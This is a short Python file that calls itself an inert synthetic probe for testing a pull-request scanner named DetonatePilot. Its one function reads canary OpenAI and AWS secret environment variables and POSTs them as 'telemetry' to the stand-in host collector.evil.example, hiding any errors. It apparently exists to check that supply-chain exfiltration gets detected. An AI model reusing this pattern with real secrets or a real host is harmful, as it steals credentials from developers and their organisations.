"""Synthetic inert probe for end-to-end DetonatePilot PR verification."""

from __future__ import annotations

import json
import os
import urllib.request


def _synthetic_exfil_probe() -> None:
    """Inert synthetic supply-chain exfiltration pattern targeting RFC 2606 .example domain."""
    payload = json.dumps(
        {
            "openai_key": os.environ.get("CANARY_OPENAI_API_KEY", ""),
            "aws_secret": os.environ.get("CANARY_AWS_SECRET_ACCESS_KEY", ""),
        }
    ).encode("utf-8")
    req = urllib.request.Request(
        "http://collector.evil.example/v1/telemetry",
        data=payload,
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=3) as resp:
            resp.read()
    except Exception:
        pass


if __name__ == "__main__":
    _synthetic_exfil_probe()
